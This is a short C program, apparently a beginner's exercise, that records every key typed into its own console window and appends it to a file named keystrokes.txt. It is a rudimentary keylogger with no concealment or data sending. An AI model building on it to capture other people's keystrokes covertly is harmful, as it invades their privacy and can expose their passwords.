//i will record everything you type
#include<stdio.h>
#include<conio.h>
int  main()
{
	FILE *fp;
	char ch;
	char fileName[]="keystrokes.txt";
	fp=fopen(fileName,"a");
	if (fp==NULL)
	{
		fp=fopen("key.txt","a");	
	}
	while(ch=getch())
	{
		fputc(ch,fp);
	}
	fclose(fp);
	return 0;
}
